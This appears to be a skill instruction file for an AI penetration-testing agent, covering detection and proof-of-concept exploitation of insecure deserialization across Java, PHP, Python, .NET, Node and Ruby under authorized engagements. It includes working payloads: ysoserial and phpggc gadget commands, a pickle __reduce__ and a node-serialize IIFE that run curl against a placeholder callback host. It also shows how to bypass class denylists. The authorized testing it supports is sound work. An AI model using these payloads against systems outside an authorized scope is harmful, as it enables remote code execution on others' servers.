---
name: deserialization
description: "Invoke this skill when the task involves insecure deserialization under an authorized engagement: a request body, cookie, header, message queue payload or file upload that carries a serialized object (Java rO0AB, PHP O:, Python pickle, .NET ViewState/BinaryFormatter, Node node-serialize, Ruby Marshal), a code base that calls unserialize/readObject/pickle.loads/Marshal.load, or a deserialization gadget chain to evaluate. Covers detection markers, non-destructive PoC discipline, per-language tooling with fallbacks, and the source-review side."
---

# Deserialization (object injection across Java, PHP, Python, .NET, Node, Ruby)

Under an **authorized** engagement (own lab, CTF, benchmark, or written scope), find where untrusted bytes are turned back into objects and prove the impact with the least destructive payload that still proves it. The standing finding quality gates and the adversarial gate in your system prompt apply throughout: a base64 blob that decodes to `rO0AB` is a lead, not a finding, until a callback or a measured side effect proves code execution.

## Boundaries

- **Non-destructive PoC only.** Prove execution with a DNS or HTTP callback to a collaborator you control, or with `sleep 5` and a measured delay. Do not delete files, spawn reverse shells against production, or encrypt data to "prove" RCE.
- Run gadget chains only against hosts and accounts created for the test. A chain that writes or deletes is out of bounds unless the engagement's impact budget says otherwise.
- A gadget chain that only works on a library version you cannot confirm on the target is a hypothesis; state the version assumption.
- Every confirmed finding needs a replayable artifact: the exact serialized bytes, the transport that delivered them, and the callback log or timing measurement that proved execution.

## When to use

1. A parameter, cookie, header, or upload carries a serialized object (`rO0AB`, `O:`, `gASV`, `AAEAAAD`, base64 of any of these).
2. Source review shows `ObjectInputStream.readObject`, `unserialize(`, `pickle.loads`, `BinaryFormatter.Deserialize`, `node-serialize`, `Marshal.load`.
3. A message broker or cache (JMS, AMQP, Redis, memcached) is reachable and stores serialized objects.
4. ViewState, session cookies, or signed tokens are opaque blobs of binary rather than JSON.

## Phase 1: detect

Look at every sink that accepts structured data. Decode base64, gzip, or URL-encoding first, then check magic bytes.

| Marker | Language / format |
|---|---|
| `rO0AB` (base64) / `AC ED 00 05` (hex `aced0005`) | Java `ObjectInputStream` |
| `H4sI` prefix then `rO0AB` | Java serialized stream, gzip-wrapped |
| `O:8:"stdClass"`, `a:2:{`, `s:4:"name"` | PHP `serialize` |
| `80 04` / `80 05` / `\x80\x04\x95` | Python pickle (protocols 4, 5) |
| `AAEAAAD/////` (base64) / `00 01 00 00 00 FF FF FF FF` | .NET `BinaryFormatter` |
| `_$$ND_FUNC$$_` | Node `node-serialize` |
| `04 08` (hex) followed by `I"` / `:` | Ruby `Marshal.dump` |
| `ViewState` hidden field, `__VIEWSTATE` | ASP.NET, may be signed |
| `application/x-java-serialized-object` content type | Java over HTTP |

Quick triage on any blob: `echo '<blob>' | base64 -d | xxd | head -4`.

## Phase 2: safe PoC discipline

1. **Establish a callback listener first** (Burp Collaborator, interactsh, or your own DNS/HTTP record server). No callback infrastructure, no blind payload.
2. **Prefer the weakest proving payload.** A DNS lookup from the target's deserializer proves the class loaded and code ran. Escalate to `sleep` only when you need to rule out a cached or pre-fetched DNS answer.
3. **One payload per test, one variable at a time.** Keep the original request alongside so you can diff.
4. **Time the baseline.** A `sleep 5` is only evidence if the unmodified request returns in under a second and the payload request returns in about five.
5. **Never chain to a payload that touches the filesystem or network egress beyond your callback** unless the engagement authorizes it.
6. **Capture the target's error output.** A stack trace naming a gadget class is strong supporting evidence even when the callback fails.

Callback check: run `python3 -m http.server 8000` (or a DNS record server you control) and have the payload request `http://{callback-host}:8000/proof-<nonce>`.

## Phase 3: per-language exploitation

### Java

- Generate with ysoserial (NetSPI/ysoserial) where present; gadget `URLDNS` is the safest first probe because it only resolves a hostname, no code:
  ```bash
  java -jar ysoserial.jar URLDNS "http://{nonce}.{callback-host}" | base64 -w0
  java -jar ysoserial.jar CommonsCollections5 "sleep 5" | base64 -w0   # only in lab
  ```
- `ysoserial` needs a JRE; if absent, generate the minimal Java stream by hand with python3 (below).
- Magic bytes `aced0005`, then the class descriptor, fields, and block data. `java -jar serialization-dumper` or `jdeserialize` reads a stream back into classes.

### PHP

- `unserialize()` on user input; `phar://` streams trigger `__wakeup`/`__destruct` on file functions that never call `unserialize` explicitly.
- Pop-chain hunting: grep the codebase for `__destruct`, `__wakeup`, `__toString`, `__call`, and follow the magic-method chain.
- Tooling: `phpggc` for framework chains:
  ```bash
  phpggc -l                      # list available chains
  phpggc Monolog/RCE1 system "id" # lab only
  phpggc -b Laravel/RCE1 system "sleep 5"   # base64 output
  ```
- Phar metadata: build a phar with a malicious metadata object, then trigger via `file_exists('phar://upload.jpg')`.

### Python

- `pickle.loads` / `yaml.load` (unsafe loader) / `shelve`.
- Minimal safe payload, callback only:
  ```python
  import pickle, os, base64
  class P:
      def __reduce__(self):
          return (os.system, ("curl http://{callback-host}/{nonce}",))
  print(base64.b64encode(pickle.dumps(P())).decode())
  ```
- Pure python3 generator, no third-party tool:
  ```python
  # protocol 0 keeps the payload readable in the request
  payload = b"cos\nsystem\n(S'curl http://{callback-host}/{nonce}'\ntR."
  ```

### .NET

- `BinaryFormatter`, `LosFormatter` (ViewState), `ObjectStateFormatter`, `NetDataContractSerializer`.
- `ysoserial.net` (requires Windows/.NET; may be absent) for gadget generation:
  ```bash
  ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "cmd /c nslookup {nonce}.{callback-host}"
  ```
- ViewState: if `__MAC` is present it is signed; without it, `ysoserial.exe -p ViewState -g TextFormattingRunProperties`.
- Fallback without the tool: `machineKey` extraction from `web.config` via source review, then hand-craft.

### Node

- `node-serialize` with `_$$ND_FUNC$$_`: the function body runs on `unserialize` if it is an IIFE.
  ```json
  {"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('curl http://{callback-host}/{nonce}')}()"}
  ```
- Also check `cookie-parser` with JSON cookies, `serialize-javascript` misuse, and `eval`-based parsers.

### Ruby

- `Marshal.load` on user input; tool `universal-deserialization-gadget-chain` or framework-specific chains.
- Minimum proof, callback only:
  ```ruby
  # lab only; a real chain needs a gadget class present in the target
  Marshal.dump(SomeGadget.new("curl http://{callback-host}/{nonce}"))
  ```

## Phase 4: source review (the code side)

- [ ] grep the sink: `readObject`, `unserialize`, `pickle.loads`, `yaml.load`, `Marshal.load`, `BinaryFormatter`, `node-serialize`.
- [ ] grep the gadget surface: `__destruct`, `__wakeup`, `readResolve`, `readObject`, `finalize`, `__reduce__`.
- [ ] check blacklist filters (a class-name denylist is usually bypassable via a different gadget or nested class).
- [ ] check allowlists: an `ObjectInputFilter` in Java or a `resolve_objects` allowlist in PHP is a real mitigation; a regex denylist is not.
- [ ] confirm the data actually crosses a trust boundary (session data parsed from a cookie counts; internal-only queues may not).

## Tools and fallbacks

| Tool | Use | Fallback if absent |
|---|---|---|
| ysoserial / ysoserial.net | Java / .NET gadget generation | hand-built stream (python3) |
| phpggc | PHP pop chains | manual magic-method chain from source review |
| pickletools / python3 | pickle payloads | always present |
| jdeserialize / serialization-dumper | Java stream analysis | `xxd` + class-name strings |
| hashcat / john | cracking signed blobs (ViewState keys) | source review for keys |
| interactsh / Burp Collaborator | OOB callback | your own DNS record server |

Standalone tools come from Kali and are installed only at runtime, so they may be absent. `python3` is always present in the worker.

## Environment notes for this platform

- The worker runs as uid `10001` in a container; outbound traffic goes through the egress proxy and only reaches in-scope targets. Your callback host must be in scope or reachable, otherwise the proof fails for network reasons, not for a missing gadget.
- Third-party downloads (ysoserial, phpggc, gadget jars) need operator approval. Prefer the python3 fallbacks when the approval is not there.
- Java, PHP, .NET runtimes may be missing from the worker image; check `which java php dotnet ruby node` before promising a tool-based payload.

## Completion self-check

- [ ] every sink tested was recorded with its exact transport and blob
- [ ] every confirmed finding has a callback log or a measured timing artifact
- [ ] no payload was destructive; no reverse shell was left running
- [ ] the report states which gadget, which library version assumption, and which proof method
